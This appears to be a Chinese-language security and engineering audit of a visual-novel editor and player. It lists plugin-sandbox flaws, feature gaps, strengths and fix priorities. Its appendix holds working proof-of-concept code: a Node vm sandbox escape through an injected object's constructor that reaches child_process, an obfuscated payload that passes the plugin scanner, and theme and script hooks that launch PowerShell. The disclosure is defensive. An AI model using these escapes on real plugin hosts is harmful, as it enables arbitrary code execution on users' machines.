| **PLG-4** | High | **启用状态重启后不恢复**：`runtimeInstances` 是进程内 Map，重启即空；`loadState()` 却从磁盘读回 `enabled:true` → `list()` 报告已启用，`invoke()` 抛 `ENOINSTANCE`（`registry.cjs:298`）。全仓库无启动时 `enable()` 调用 |
| **PLG-5** | High | **插件系统没有产品级接入点**：唯一调用方式是在插件管理器里手输命令名 + JSON 参数（`PluginManagerModal.vue:148`）。没有 `onSceneSave`/`onNodeCreate` 之类钩子 → 该系统目前是**开发者 shell** |
| **PLG-6** | Medium | **清单可事后提权**：只有入口文件被哈希（`registry.cjs:159`）；`plugin.json` 每次启用都**重新读取并直接信任**，`entry.manifest` 被静默替换（`:229`），权限即完整能力集（`:186-188`）。安装时声明 `"permissions": []`，之后只改 `plugin.json` 加入 `storage`/`scene:write` → 入口哈希仍匹配、新权限被授予、UI 显示新清单**且无任何变更告警** |
| **PLG-7** | Medium | **启用失败泄漏活 worker**：**实证** activate 失败后 `sandbox.worker !== null`，泄漏的线程会阻止进程退出。`registry.cjs:257` 只在激活成功后才登记实例 → 每次失败的启用都**孤立一个带活跃 vm 上下文的 worker**（可重复、无上限）。另外 `:311-321` 在错误信息匹配 `/截止时间\|terminate/i` 时**只从 Map 删除而不 terminate**（插件抛 `new Error('terminate')` 即可孤立自己的 worker）；`jsRuntime.cjs:172` 的 `error` 处理器不清 `this.worker` |
| **PLG-8** | Medium | **WASM 内存上限只覆盖 memory 段，且不校验导入类型**：**实证** `import visunovia.log AS MEMORY (no max)` → `allow, memory=null`；`(max=4GiB)` → `allow, memory=null`；只有 memory 段 `max=513 pages` 才 reject。data/element 段（9/11）完全忽略。目前**仅因为 `importObject` 是固定字面量**才没被利用（实证实例化报 `memory import must be a WebAssembly.Memory object`）——这是一个对象字面量的巧合，不是扫描器的保证 |
| **PLG-9** | Medium | **IL facade 分发不是白名单**：`facade.cjs:161-327` 是普通对象字面量 + 裸 `FACADE[key]`（`:325-327`）。**实证** `call System.Math::constructor` 通过扫描，解释器返回 `[7,8]` 且 `Array.isArray === true`（一个**宿主 realm 的 Array 进入了插件的值空间**）。未能升级为能力（`ldfld`/`stfld` 要求 `__host==='Random'`，也无从取得 JS 函数值），但它否证了"调用落在白名单上" |
| **PLG-10** | Medium | **`throw` 操作数长度错误导致扫描器解码错位**：`il/opcodes.cjs:68` 写 `['throw', 4]`，而 ECMA-335 Partition III 规定 `throw` **无内联操作数**（解释器实现是对的：`interpreter.cjs:365` 直接弹出抛错）。因此**每一个含 C# `throw` 的真实程序集都会被错误解码**（跳过 4 个真实字节且不再校验）。更一般地，扫描器只校验从偏移 0 开始的线性解码，通过分支到达的字节会被当操作数校验而解释器按指令解码（`interpreter.cjs:158-179`）。因解释器使用同一白名单并在运行时重新解析每个被调用方，**未发现能力升级**——但会造成合法程序集被误拒（`IL_UNSUPPORTED_OPCODE`） |
| **PLG-11** | Medium | **主进程未处理 rejection 风险**：若 `this.worker` 非 null 而 worker 已停止，`postMessage` 会抛两次（`:198,:205`）→ 未处理 rejection；`apps/editor-desktop` 下**没有** `process.on('unhandledRejection')`，按 Node 默认行为会终止主进程。未确定性复现（依赖 error/exit 顺序） |
| **PLG-12** | Medium | `events:emit` 权限在 `manifest.cjs:19` 注释里写「装载时剥离」，但 `registry.cjs` **无剥离代码** → 实际是**静默无效**，而 README 把它列为可用权限。`scene:write` 在 `HOSTCALL_PERMISSIONS`（`:366`）里有，但 `jsRuntime.cjs:61-67` **没有**把它暴露给 JS，IL/WASM 也没有 hostcall 路径 → 休眠授权可能在某天静默生效 |
| **PLG-13** | Medium | IL/WASM 运行时**没有任何 hostcall**（`HOSTCALL_PERMISSIONS` 只在 JS 路径生效），而 README「插件通过沙箱 hostcall 访问宿主服务」未区分运行时 |
| **PLG-14** | Low | 超时判定用**字符串匹配** `/截止时间\|terminate/i`（`registry.cjs:313`）→ 插件自身报错含该词即被误停用；IL 日志被丢弃（`IlPluginInstance` 无 `.logs`，`getLogs` 对 IL 恒返回 `[]`）；`plugin-state.json` 固定临时文件名（并发保存互相交错）且 `loadState` 完全信任其 JSON；activate 窗口实为 10 s（`jsRuntime.cjs:246`），README 的"5 秒"只适用于 `invoke`；`activate(api)` 钩子是死代码（`message.entryExport` 从不发送，`:100-102` 读的是全局而非模块导出） |

---

## 8. 功能缺口（对照 README / 路线图）

### 8.1 README 声明 vs 实现

| README 位置 | 声明 | 实际 |
|---|---|---|
| :83, :107-115 | 插件四时点扫描 + 沙箱隔离 | **沙箱可逃逸、扫描可绕**（SEC-1）；且无 rehydrate（PLG-1） |
| :79, :119 | Assembly「经沙箱加载」 | `new Function`，不是沙箱（SEC-4/SEC-5） |
| :77 | 播放器支持跳过/自动 | **两者在 `textSpeed>0`（默认）下都不工作**（ENG-6/ENG-7） |
| :77 | 键盘 Ctrl 跳过 | 语义有 bug：`App.vue:85-90` 无 `event.repeat` 守卫，按住 Ctrl 会反复开/关；Ctrl+S/Ctrl+A 也会触发 |
| :77 | 历史/存档/读档 | 有，但**无 rollback**、**无已读记录**、无缩略图、无自动存档、固定 6 槽 |
| :78 | 自定义主题可换肤 | 有，但编辑器侧执行主题 JS 导致 SEC-2 |
| :79 | `.csx` 播放器「给出明确警告」 | 只有 `console.warn`（玩家看不见）；且**空脚本在 `.csx` 检查之前就 return**，缺失脚本连警告都没有 |
| :203 | 本地化「自动解析并多语言支持」 | 编辑器缺 70-82 键；**播放器自身 UI 零本地化**（§8.3） |
| :144-167 | 节点 6 类 + 12 子类型 | 实际 **14 类**（新增 Label/Jump/Input/Random/Choice/CharacterControl/Resource/CustomEvent），README 未同步 |
| :285-286 | 链接「技术架构文档」「项目分析报告」 | 两份路线图描述的是 **React 18 + Zustand + React Flow**，实现却是 **Vue 3 + Pinia + BaklavaJS**；docx 是 **v0.2.0-alpha / ASP.NET Core + C#** 时代的报告，与当前版本无关。docx 还提到 `.trae/specs/` 16 个规格文档——**仓库中不存在 `.trae/`** |

### 8.2 标准 VN 能力缺失

| 能力 | 状态 | 依据 |
|---|---|---|
| 回溯滚动（rollback） | **无** | 全仓库检索 `rollback\|rewind\|回滚` 只命中路线图、`history.reverse()` 与无关代码 |
| 已读文本记录（skip unread） | **无** | 检索 `seen\|readText` 只命中存档/资产管道；`pushHistory` 是唯一记录且只保留 500 条、快照只存末 50 条 |
| 子场景调用/返回 | **无** | `GameRuntime.sceneStack`（`engine-core.mjs:222`）赋值后**从未使用**；`EndNode` 只有 `end_game`/`return_to_menu`/`jump_to_scene`，跳转单向 |
| 存档版本与迁移 | **无** | `contentServer.cjs:208-221` 的记录无 `formatVersion`；`manifest.formatVersion` 从不持久化/比对 |
| 视频播放 | **无** | 无 `<video>`、无视频子类型、无 `video` 资源类型消费方（内容服务器仅知道 MIME） |
| 界面语言选择 | **无** | `client.ts:134-141` 只匹配 `zh-CN\|en-US\|ja-JP`，`zh-TW.po`（39 KB）永远选不到 |
| 确定性随机 | **无** | `RandomNode` 用 `Math.random()`（`:462`），无法做确定性回归 |
| 自动更新 / 崩溃上报 | **无** | — |
| 多场景标签页 | **无** | — |

### 8.3 逐节点 / 逐子类型覆盖（解释器实际行为）

**14 个注册节点类型全部有 `case`**（这是优点），问题在**子类型与回退**：

| 节点 | 状态 | 失败模式 |
|---|---|---|
| `StartNode` | ✅ | 重复 StartNode 静默取第一个，第二个变孤儿（`:191`） |
| `EndNode` | ✅ | `jump_to_scene` 缺 `sceneId` 静默变 `endGame`（`:500`）；`:317` 的 `endScene` 分支**不可达** → `client.ts:329-338` 的"按 manifest 顺序进下一场景"是**死代码** |
| `DialogueNode` | ⚠️ | `speakerKey` **从不读取**（说话人名无法本地化）；`voiceCount:0` → **播放 voice1**（`parseCount` 回退）；`voiceCount>5` 静默截断 |
| `EventNode` | ⚠️ | 音频/场景类可用；`changeBackground.transition:'slide'`（编辑器提供该选项）**等于瞬切**；`cameraShake.intensity/mode` 忽略；`playMod..setModVolume` 走 `HTMLAudioElement` 而播放器**没有 `chiptune3`**（只在编辑器里）→ 追踪器模块**静默无声** |
| `CharacterControlNode` | ✅ | `displayName = characterId`（原始 id），而 `ShowCharacter` 用 `displayId` → **名字框显示不一致** |
| `BranchNode` | ⚠️ | 求值抛错 → **静默走 false**（`:403-406`）；缺端口 → ENG-1 |
| `LogicNode.setVariable` | ⚠️ | **`'0'`/`'false'` 被存成字符串**（`numeric('0') \|\| '0'`）→ `truthy('0')` 为真，同时 `zero == 0` 也为真 → 变量既"等于 0"又"为真"；不通知 Assembly 的 `onVariableSet` |
| `LogicNode.conditional` | ❌ | 字符串比较**恒假**（ENG-10）；可注入（ENG-11） |
| `LogicNode.delay` | ✅ | `setTimeout` 不可取消，回到标题后仍会触发 |
| `ChoiceNode` | ⚠️ | `optionCount:0` → **提供 2 个选项**；`>6` **静默截断为 6**（实证 10 → 6）；缺端口 → ENG-1 |
| `RandomNode` | ⚠️ | **权重 0 被当作 1**（`:458`）→ 0 权重分支仍被选中（实证 257/400 次）；单测因为三条端口都连同一节点而**把这个 bug 断言掉了** |
| `InputNode` | ⚠️ | `waitMode` 忽略；`timeoutSeconds>0` 时**点击/「继续」按钮无效**（未设 `advanceResolver`）；计时器不清理，会误清**新的**提示 |
| `JumpNode` | ✅ | 缺标签正确报错；重复标签静默取最后一个 |
| `LabelNode` | ✅ | 直通 |
| `ResourceNode` | ⚠️ | `resourceType` 忽略，**一律按 `Image` 预加载** → 音频/视频/字体预加载静默无效（`onerror` 直接 resolve） |
| `CustomEventNode` | ❌ | **同一份文件两种语言**（见下）；空脚本静默 no-op；脚本内 `registerHooks` 注册的钩子**被丢弃** |
| 其它 `type` | ❌ | `console.warn` 后**直通**（`:507-510`）；且不规范化旧类型名（编辑器会纠正 `start`/`dialogue_node`，播放器不会，`:153`）→ 旧工程在播放器里"缺少入口节点" |

**CustomEventNode 的双语言冲突（尤其值得注意）**：编辑器把脚本按 **C# 风格 DSL** 解析（`SUPPORTED_NAMES` = `Event.CreateWindow/…/CameraShake`，另有 `Extension.*`、`System.Toast|PowerShell`，其它一律 `throw`），Inspector 甚至展示了该语法；播放器把**同一份文件**喂给 `new Function` 当 **JavaScript** 执行。于是：

- 按编辑器文档写的脚本 → 播放器 `SyntaxError`（只有 `console.warn`）；
- 播放器能跑的 JS 脚本（仓库自带样例就是这样）→ 编辑器预览 `parseCustomEventScript` 抛错。

**没有任何一方给出可见提示。**

---

## 9. 做得好的地方（同样重要）

1. **加密容器设计是专业的，且核心不变量经得起验证。**
   - **Nonce**：信封、**每个文件**、entries 表各用独立 `crypto.randomBytes(12)`（`vnpkg.cjs:269,282,303`）；密钥每包重新生成；更关键的是 **fileKey 按路径派生**：`HKDF(contentKey, salt=entriesKey, info='VNPKG/v1/file:'+path)` —— 即使 nonce 碰撞也无法跨文件碰撞。**无固定/零/计数器/路径派生 nonce，无任何 (key,nonce) 复用**（含 entries 表与文件之间）。**【实证】** 同一工程打两次包，信封 nonce、entries nonce、entries 密文三个都不同。
   - **AAD**：文件绑定 `VNPKG/v1/f:<规范路径>`，写读两侧用同一 `normalizeEntryPath`；entries 表绑定完整 70 字节头部（magic、version、口令标志、临时公钥、盐、信封 nonce、信封长度全都认证）。**换位/重排攻击双重失效**（密钥也按路径派生）。**【实证】**
   - **口令标志不可降级**：翻转标志位 0→1 得 `EPASSPHRASE`，1→0 得 `EWRONGKEY`（标志在 AAD 内）。**【实证】**
   - **路径穿越在读取侧被正确阻断**：容器读取是 Map 查找；两级 `normalizeEntryPath` 拒绝空段/`.`/`..`/NUL；`ProjectSource._resolve`、`serveStatic`、存档槽正则都做了根前缀校验。
2. **解释器刻意拒绝 eval**（`engine-core.mjs:11` 注释与实现一致）：条件表达式是手写递归下降解析器（`:14-132`），没有把场景文本变成代码。这是本项目中**少数"声称是沙箱就真的是沙箱"**的地方。
3. **插件清单校验 fail-closed 做到位**：反向域名 id、保留域拒绝、entry 扩展名与路径段校验、权限词表白名单、`apiVersion` 强校验、60 KB 上限。
4. **TOCTOU 防护扎实**：启用前重算入口 SHA-256 与安装时比对，不符即拒绝并要求重装；符号链接拒绝；文件数/总大小上限。
5. **写盘可靠性三层**：`writeFileAtomic`（临时文件 + rename）、`writeFileAtomicWithBackup`（`.prev`）、`backupIfDestructiveOverwrite`（空图覆盖时打时间戳永久备份）——针对"竞态写坏场景图"的历史问题有明确设计。
6. **本机服务考虑了 DNS rebinding**：`server.cjs:129-144` 与 `contentServer.cjs:56-73` 都校验 `Host` 必须回环、跨站 `Origin` 拒绝。
7. **Electron 基线配置正确**：所有窗口 `contextIsolation: true` + `nodeIntegration: false`；`shell.openExternal` 限定 https；IPC 处理器用 `BrowserWindow.fromWebContents(event.sender)` 自作用域。
8. **XSS 收口认真**：两个 `v-html` 汇点都过 `DOMPurify`（`InspectorPanel.vue:1173`、`PreviewPopup.vue:330`），`ADD_TAGS` 只加 ruby/rp/rt/i/u/mark/span。
9. **63 个单测覆盖了扫描器/解释器/加密容器的核心不变量**（含"篡改任一密文条目被 GCM 拒绝""无私钥进程无法解封""口令缺失/错误/正确""路径穿越拒绝"），质量高于同类个人项目；编辑器 `vue-tsc` 零错误。
10. **播放器的 Promise/定时器卫生总体不错**：音频失败全部 `play().catch(...)`；打字机 interval 正确清理；keydown/keyup 在 unmount 时移除；主题 `<style>` 注入幂等。

### 9.1 补充：插件子系统中**确实成立**的防线（逐条核对过，不是漏看）

写报告时最需要避免的是把"声称的防护"当"已验证的防护"。以下每一条都是实际读代码 + 运行验证后**确认成立**的：

1. **vm 上下文全局是干净的**（实证）：`process`、`require`、`Buffer`、`module`、`exports`、`__dirname`、`setTimeout`、`setInterval`、`queueMicrotask`、`fetch`、`XMLHttpRequest`、`WebSocket`、`TextEncoder`、`global` 在上下文内全部 `undefined`。README 关于"上下文无 process/require/Buffer/网络/定时器"的说法**在全局层面是成立的**——失陷点是**宿主对象泄漏**（SEC-1），不是全局泄漏。
2. **ESM 逃逸被关闭**（实证）：上下文内动态 `import()` 抛 `ERR_VM_DYNAMIC_IMPORT_CALLBACK_MISSING`。
3. **入口文件 TOCTOU 真正防住了**：启用时对安装时记录的哈希比对，且**被扫描/被哈希/被执行的是同一份内存 Buffer，无二次读取**（`registry.cjs:210-221,239`）——唯一的缺口是清单文件（PLG-6）。
4. **路径处理扎实**：`pluginDir` 拒绝 `/`、`\`、`..`；`normalizeEntry` 拒绝绝对路径/盘符/`..`/`.`/空段/NUL 并强制扩展名；符号链接（入口与目录成员）拒绝；拷贝时限制文件数与总大小。storage 命名空间 = 规范化 id，后端再 sanitize 为 `[a-zA-Z0-9.-]`，键只作 JSON 属性——无穿越。
5. **hostcall 权限门在每次调用上生效且 fail-closed**，包括 `__proto__`/`constructor` 这类名字（`permissions.includes` 检查在服务查找之前就拒绝）；首参恒为注册表提供的插件 id。
6. **WASM 的硬性检查有效**（实证）：start 段拒绝；`count>1`/无 max/`max>512 pages` 拒绝（513 → reject）；非 `visunovia`/非 `log|now` 导入拒绝；wasm 内越界读字符串会 trap。
7. **`worker.terminate()` 确实能打断热循环**（实证）：wasm 的 `loop br 0` 热循环被终止且 worker `exit` 事件触发（约 1.5 s）；JS 紧循环同样（现有单测）。
8. **IL 的能力边界是本次审计中唯一"声称是沙箱、检查后也确实是沙箱"的部分**：无 P/Invoke、无反射（拒绝的命名空间/类型 + facade 无对应条目）、操作码白名单不含 unsafe/指针/数组操作、无 `FieldRVA`、字段访问限于自身 Field 表或私有 Random 伪造、栈下溢 trap、被调用方在运行时重新解析。**未能找到任何从 IL 逃逸到宿主能力的路径**。
9. **预算机制在它覆盖的范围内是正确的**：每次 invoke 重置、逐指令递减、耗尽抛错、每帧至少每 4096 条指令检查一次截止时间、调用深度 ≤32（现有单测覆盖）。失效点是**内存分配**（PLG-1）与**执行前的解析**（PLG-A）。
10. **日志/参数上限存在**：worker 50 条、主进程 200 条、wasm 200 条、参数 ≤32。
11. **"critical 结论一律拒绝"在安装、启用、IL 实例内部三处实现一致**。
12. **扫描器与解释器的操作码/操作数表逐条比对基本一致**：唯一分歧是 `throw`（PLG-10）与 fail-safe 的 `newobj`-on-MethodDef 不对称。

---

## 10. 工程化与交付风险

### ENG-1 仓库状态失真（最紧急的非安全项）【实测】

```
$ git status --porcelain | wc -l   → 105
$ git ls-files | wc -l             → 157
```

**未跟踪的关键子系统**：

```
?? apps/editor-desktop/lib/                      # 整个插件系统（扫描器/三运行时/IL 解释器）
?? apps/editor-desktop/mcp.cjs                   # MCP 服务
?? apps/player-desktop/lib/                      # vnpkg.cjs / contentServer.cjs / source.cjs / keys.cjs
?? Visunovia.Player/src/{engine,game,components} # 整个播放器
?? scripts/                                      # pack-project.cjs 等全部构建脚本
?? tests/{editor-plugins,editor-mcp,player-engine,player-package}.test.cjs
```

`git show HEAD:apps/player-desktop/main.cjs` 只有 **61 行**（复用编辑器 `server.cjs` 的占位实现，**完全不能读 `.vnpkg`**）。即「加密游戏包 + 独立播放器」这一主打能力**从未进入版本库**。

**风险**：当前工作区是唯一副本。CI 绿灯不代表任何真实功能可用。

### ENG-2 CI 不验证任何核心代码

`.github/workflows/playwright.yml` 只做三件事：`npm ci` → `npx playwright install` → `npx playwright test`。因此：

- **63 个 Node 单测（插件扫描器、加密容器、解释器）完全不在 CI 中**；
- **前端没有构建步骤**，而 Electron 规格需要 `www_build` 才能启动；
- `playwright.config.ts:36-50` 定义了 chromium/firefox/webkit 三个 project，但 Electron 规格只在 chromium 下有意义；
- `tests/scene-switch-smoke.spec.ts:15` **直接依赖 `~/Documents/Anubis`** 这个本机项目 → 在任何其他机器上必然失败；
- `tests/example.spec.ts` 仍是 Playwright 模板（访问 `playwright.dev`）。

**建议**：CI 增加 `node --test tests/*.cjs`、两个 `vue-tsc --noEmit`、`client:build` + `player:client:build`；把 Electron 规格隔离到单独 workflow 并去掉对本机路径的依赖。

### ENG-3 打包与分发

`apps/player-desktop/electron-builder.json` 缺 `appId`、图标、代码签名、NSIS 安装器（只有 `target: ["dir"]`）、自动更新；Windows SmartScreen 会对未签名 exe 报警。编辑器 `build.files`（`package.json:33-39`）把 `apps/player-desktop/**/*` 打进了**编辑器**产物（冗余）。`dist-*` 产物已过期约两个月。

### ENG-4 类型与死代码

- 播放器 5 个类型错误：`client.ts:282,283`（`runtime` 可能 null 却直接解引用）、`client.ts:513`（`node.pause()` 作用在 `Element`）、`TitleScreen.vue:19`（模板引用**未定义**的 `manifestVersion` → 「关于」里显示「引擎格式 v」后为空）。
- `useConnectionColors` 返回值在 `BaklavaEditor.vue:434` 被丢弃 → `destroy()` 永不调用 → `MutationObserver({subtree:true})` + 4 个图订阅**每次挂载累积泄漏**。
- `useResourceRegistry` store 无引用；`useUndoRedoStore.initializeWithState` 死代码；`core.ts:17` 的 `fallbackLanguage` 赋值后从未使用（声明的回退链不存在）。
- `useNodeGraphStore.ts:277 updateNodeProperty()` 忽略全部三个参数（空实现）。
- `useLorImport.ts:119` 硬编码 `C:/Users/Plana/...`。
- 两个 `useFix*.ts` 是掩盖 BaklavaJS 表达式/选择缺陷的补丁：`useFixConnectionRedraw.ts:33` 每次拖拽结束强制 `editor.hooks.load.execute({})`（整图 ConnectionWrapper 重挂载）；`useFixNodeSelection.ts:49-57` 用 `setTimeout(0)` 打补丁。应上报上游而非长期本地修补。

### ENG-5 性能

节点图同步 `syncNodes` 为 **O(D·M·N)**（`nodeTypeUtils.ts:176-180` + `:79-91` 嵌套遍历），**每次变更跑两遍**（事件订阅 + `captureUndoState`→`serializeGraph`），外加两次深拷贝 JSON。200 节点/300 连线时约千万次比较 + 每次约 1 MB 序列化。`FileExplorer`/`ProjectPanel`/`ConsolePanel`（2000 条）/`FolderTreeNode` **均无虚拟滚动**。`CharacterManagerModal.vue:233-238` 拖锚点时**每个 pointermove 发一次完整 `PUT /project/characters/config`**（约 120 次/秒）。`getDrives()` 每次调用都 `execFile('powershell.exe', …)`（FileBrowser 挂载即触发）。

---

## 11. i18n 与无障碍

### 11.1 编辑器

| | zh-CN | en-US | ja-JP | zh-TW |
|---|---|---|---|---|
| PO 条目 | 639 | 625 | 624 | 622 |
| 代码引用 msgid | 396 | 396 | 396 | 396 |
| 本语言缺失 | **70** | **80** | **80** | **82** |
| 缺失且无回退（显示原始 key） | 1 | 1 | 1 | 3 |

- **整个 `json.*` 命名空间（50 个键）在四个 PO 文件中一个都没有**（`JsonConversionDialog.vue` 全部靠硬编码英文回退）→ 中文/日文界面里该对话框**永远是英文**。
- `projectSettings.loadFailed` 在四种语言下都把 key 原样显示（`tSync` 返回 msgid 本身为真值，`|| '项目设置加载失败'` 永不触发）。
- 17 个键只在 zh-CN 存在：`nodes.{label,jump,random,input}`、`props.{branchCount,labelName,prompt,targetLabel,timeoutSeconds,waitMode,weight}`、`inputWait.*` → **新增节点类型（Label/Jump/Input/Random）在其它语言下显示中文**。
- 大量组件**零 `t()` 调用**：`PreviewPopup.vue`（743 个 CJK 字符/97 行）、`BaklavaEditor.vue`、`FileExplorer.vue`、`ProjectPanel.vue`——界面文案硬编码中文。

### 11.2 播放器

`Visunovia.Player/src/components/*.vue` 实测：

```
App.vue               CJK_chars=35   i18n_calls=0
TitleScreen.vue       CJK_chars=22   i18n_calls=0
StageView.vue         CJK_chars=35   i18n_calls=0
PreferencesScreen.vue CJK_chars=39   i18n_calls=0
SaveLoadScreen.vue    CJK_chars=15   i18n_calls=0
GameMenu.vue          CJK_chars=30   i18n_calls=0
HistoryScreen.vue     CJK_chars=12   i18n_calls=0
EndScreen.vue         CJK_chars=10   i18n_calls=0
```

`lib/po.cjs` **只用于游戏内容**翻译（`source.cjs:124` 读 `Locales/*.po`），引擎界面文案（开始游戏/存档/设置/跳过/剧终）全部硬编码中文。**一个英文或日文游戏，玩家看到的是中文菜单。**

另有：`Locales/<lang>.po` 缺失时服务端返回 `{}`，客户端又丢弃返回的 `languages` 列表 → `t(key, fallback)` 回退到节点原始 `text`，而依赖 key 的作者通常把 `text` 留空 → **空台词且无警告**（无回退语言链）。PO 解析器对畸形输入**静默丢弃**、`#, fuzzy` 条目**照常使用**、不支持复数形式。

### 11.3 无障碍

4 个模态框声明 `aria-modal="true"` 却**无焦点陷阱、无 Esc 关闭**：`CharacterManagerModal:8`、`ExpressionManagerModal:4`、`SceneManagerModal:189`、`PluginManagerModal:166`（对照组 `NewProjectModal`/`WelcomeModal`/`ProjectPreferencesModal`/`FileExplorer` 都有）。`BackendConnectionModal:5` 在全屏遮罩上写 `aria-modal="false"`。状态指示有纯颜色编码（修改点）。

---

## 12. 修复优先级

### P0 —— 当周，安全（改动小、收益最大）

1. **`setWindowOpenHandler` 收紧**：非自有 URL 一律 `{ action: 'deny' }`，外链走 `shell.openExternal`；**所有窗口加 `will-navigate` 守卫**；两个应用加 CSP。（SEC-5 的一半，以及 SEC-2/3/4 的横向移动路径）
2. **`System.*` 与主题 JS 默认禁用 + 首次执行确认**；引入**项目信任**机制（SEC-2、SEC-3）。
3. **插件 JS 运行时不再注入宿主对象**（`vm.constants.DONT_CONTEXTIFY` / null-prototype 沙箱 + 上下文内定义 API + 遮蔽 `Function.prototype.constructor`）；扫描器换 AST 规则（SEC-1）。
4. **IL 元数据解析加边界**（`rowCount * rowSize ≤ buffer.length` + 总行数/字节上限 + 所有列读取严格越界抛错），并把整条 IL 扫描/解析路径移入可 terminate 的 worker 或加硬超时（PLG-A）。
5. **`--headless-run` 移出主进程**，判定与执行分离（SEC-4、SEC-6）。
6. **口令层改为双因子叠加**（SEC-7）。
7. **补齐插件隔离缺口**：上下文内删除 `WebAssembly`（PLG-2）；hostcall 加每 invoke 配额 + 终止后只 drain 不执行（PLG-3）；IL 预算对 facade 分配计费 + 限制字符串上限（PLG-1）。

### P1 —— 两周，数据安全与正确性

8. **撤销/自动保存簇**（DATA-1..5）：`deserializeGraph` 增加 `markSaved` 语义；`restoreScene`/`importFromContent` 统一 `initializeWithState`；加 `beforeunload`。
9. **移除保存路径上的自动连线发明**（DATA-6），改为显式「修复」操作。
10. **保存/读取语义**（ENG-4/ENG-5）：改为"恢复到该节点之后"，校验 `nodeId` 存在，加存档版本号。
11. **移除 `edges[0]` 回退**，改为明确报错；加加载期校验（ENG-1、ENG-2、E9）。
12. **`git add -A && git commit`**，CI 补单测 + typecheck + 构建（ENG-1、ENG-2）。
13. **PKG-2/PKG-3/PKG-4**：长度字段上限 + `bytesRead` 校验；`packageId` 白名单；`gunzip` 加 `maxOutputLength`。
14. **插件生命周期收敛**：清单也纳入哈希并在启用时 diff 权限（PLG-6）；启用失败 `try/finally` 必 terminate，错误路径也必 terminate（PLG-7）；加 `process.on('unhandledRejection')` 兜底（PLG-11）。

### P2 —— 一个月，功能完整性

15. **Skip/Auto 修复**（ENG-6/ENG-7）+ 增加不带 `--fast` 的 E2E。
16. **变量语义**（ENG-10/ENG-11）：改成值比较而非拼字符串；显式类型转换。
17. **补齐 VN 标准能力**：rollback、已读跳过、场景 call/return、存档缩略图/自动存档。
18. **播放器 UI 本地化**（H-7）+ 编辑器补齐 80 个 i18n 键（§11.1）。
19. **插件启动 rehydrate + 事件总线 + 接入点**（PLG-4、PLG-5）。
20. **`--selftest` 验证资产完整性**（PKG-5、PKG-6）；加负向测试用例（PKG-8）。
21. **WASM 导入类型校验与 data/element 段检查**（PLG-8）；IL facade 改 null-prototype Map + `hasOwnProperty` 分发（PLG-9）；修正 `throw` 操作数长度并用分支目标定点校验函数体（PLG-10）。
22. **打包**：appId、图标、签名、NSIS、自动更新（ENG-3）。

### P3 —— 持续

23. 节点图 O(D·M·N) 同步与虚拟滚动；角色锚点 PUT 合并；`getDrives` 缓存（ENG-5）。
24. 泄漏与无障碍（`useConnectionColors.destroy`、4 个模态框焦点陷阱）；播放器类型错误（ENG-4）。
25. 删除两个 `useFix*` 补丁并上报 BaklavaJS；清理死代码。
26. **文档治理**：删除或重写两份 React 路线图与 ASP.NET 时代的 docx；README 与实现（14 种节点、插件能力边界）对齐。

---

## 附录 A：复现命令与输出

### A.1 插件沙箱逃逸（SEC-1）

```js
// 与 lib/plugins/jsRuntime.cjs 的 buildSandbox 同构
const vm = require('node:vm')
const ctx = vm.createContext({ Math, JSON, structuredClone, Promise })
vm.runInContext(`
  const p = Math.abs.constructor('return process')()
  p.getBuiltinModule('child_process').execSync('echo SANDBOX_ESCAPED').toString()
`, ctx)
```

实测输出：

```
node v24.22.1
  console.log       -> GOT process, version=v24.22.1
  console.log       -> execSync -> SANDBOX_ESCAPED
  Math.abs          -> GOT process, version=v24.22.1
  Math.abs          -> execSync -> SANDBOX_ESCAPED
  structuredClone   -> GOT process, version=v24.22.1
  JSON.parse        -> GOT process, version=v24.22.1
  this.constructor.constructor -> typeof process = object
```

> 注意 `typeof process` 在上下文内**直接**访问是 `undefined`（与直觉一致），但通过注入对象的 `.constructor` 就能拿到宿主 `process`；`this.constructor.constructor` 同样可达。

### A.2 扫描器放行（SEC-1）

```powershell
$payload = @'
const attack = Math.abs.constructor('return pro'+'cess')()
const cp = attack.getBuiltinModule('child'+'_process')
cp.execSync('calc.exe')
'@
node -e "const {scanEntry}=require('D:/Visunovia/apps/editor-desktop/lib/plugins/scanner.cjs');
const r=scanEntry('js', Buffer.from(process.argv[1]), 'index.js');
console.log(r.verdict, r.score, JSON.stringify(r.reasons))" "$payload"
```

实测输出：

```
allow 5 [{"code":"JS_NO_CONTRACT","severity":"warning","detail":"源码未出现 activate/registerCommand，可能不符合插件约定"}]
```

### A.3 主题 JS 执行（SEC-2）

在工程 `UI/Theme/dialogue.js` 写入：

```js
window.visunoviaDesktop.systemCommand({ name: 'PowerShell', args: { script: 'calc.exe' } })
```

打开工程 → 菜单「舞台主题编辑器」（`MenuBar.vue:235-236`）→ 计算器弹出。

### A.4 自定义事件脚本（SEC-3）

场景中加一个 `CustomEventNode`，`data.code`：

```
System.PowerShell("calc.exe");
```

点「预览」，执行流到达该节点即执行。

### A.5 工具验证

```powershell
cd D:\Visunovia
# 63 个单测全部通过
node --test tests/editor-backend.test.cjs tests/editor-mcp.test.cjs tests/editor-plugins.test.cjs tests/player-package.test.cjs tests/player-engine.test.cjs

cd Visunovia.Editor;  npx vue-tsc --noEmit -p tsconfig.json   # 0 errors
cd ..\Visunovia.Player; npx vue-tsc --noEmit -p tsconfig.json # 5 errors

cd ..
git status --porcelain | Measure-Object -Line    # 105
git ls-files | Measure-Object -Line              # 157
```

### A.6 其余关键实证摘要

以下结论均通过对**项目自身模块 / 已发布二进制**运行得到（PoC 在 `%TEMP%` 完成并已删除）：

| 结论 | 实测输出摘要 |
|---|---|
| **IL 元数据无界分配**（PLG-A） | 1,404 字节合成 DLL 声明 1,000,000 行 → `RangeError` **在 233 MB 分配之后**才到达（332 ms）；原型级运行 2,000,000 行 / +464 MB **无抛错** |
| **IL 预算不约束内存**（PLG-1） | 真实解释器：`rounds=24` → 16,777,216 字符 / +29.6 MB，消耗 **245 条** IL 指令；`rounds=27` → 约 0.8 GB |
| **JS 插件绕过 WASM 审查**（PLG-2） | `typeof WebAssembly → "object"`；实例化带 `env.foo` + start 段成功，start 执行；`new WebAssembly.Memory({initial:4096})` = 256 MB |
| **hostcall 无配额**（PLG-3） | 一次 invoke（超时 300 ms）：截止时 51,635 次；**终止后 600 ms 内又 49,859 次**，合计 101,494 |
| **插件清单提权**（PLG-6） | 安装时 `permissions: []`，仅改 `plugin.json` 加 `storage` → 入口哈希仍匹配、权限被授予、无告警 |
| **启用失败泄漏 worker**（PLG-7） | activate 失败后 `sandbox.worker !== null`，泄漏线程阻止进程退出 |
| **WASM 导入类型未校验**（PLG-8） | `import visunovia.log AS MEMORY (max=4GiB)` → `allow, memory=null`；仅 memory 段 `max=513` 被拒 |
